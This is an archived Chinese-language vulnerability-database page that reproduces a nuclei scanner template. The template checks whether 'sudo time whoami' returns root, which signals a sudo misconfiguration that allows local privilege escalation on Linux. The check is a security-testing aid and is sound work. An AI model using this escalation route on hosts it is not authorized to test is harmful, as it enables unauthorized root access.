---
title: 'privesc-time: Time - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Time
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-time.yaml
biupoc_url: https://poc.biu.life/ti/PR8BUYl8a5Waa9iJX-DW_NjDPZrgkBU882nQ06plkBtwiLwcxhRmV10eblzQwiAvzHvV5APy3jNMTjKGbFs
references:
- https://www.hackingarticles.in/linux-for-pentester-time-privilege-escalation/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-time.yaml
---

# privesc-time: Time - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PR8BUYl8a5Waa9iJX-DW_NjDPZrgkBU882nQ06plkBtwiLwcxhRmV10eblzQwiAvzHvV5APy3jNMTjKGbFs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Time
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The time command is used to determine the amount of time taken by a command to execute.

## PoC

```yaml
id: privesc-time

info:
  name: Time - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The time command is used to determine the amount of time taken by a command to execute.
  reference:
    - https://gtfobins.github.io/gtfobins/time/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,time,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      time whoami

  - engine:
      - sh
      - bash
    source: |
      sudo time whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502206f43b8d69b172ed161a224496719521b8cebc3d87721e21d7992f6062d289349022100999992f48c7b7a03310e00d067290050a992345e2f33268773c57a5c1f5420f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-time-time-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-time-time-privilege-escalation.yaml)


## 参考链接

- https://www.hackingarticles.in/linux-for-pentester-time-privilege-escalation/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-time.yaml
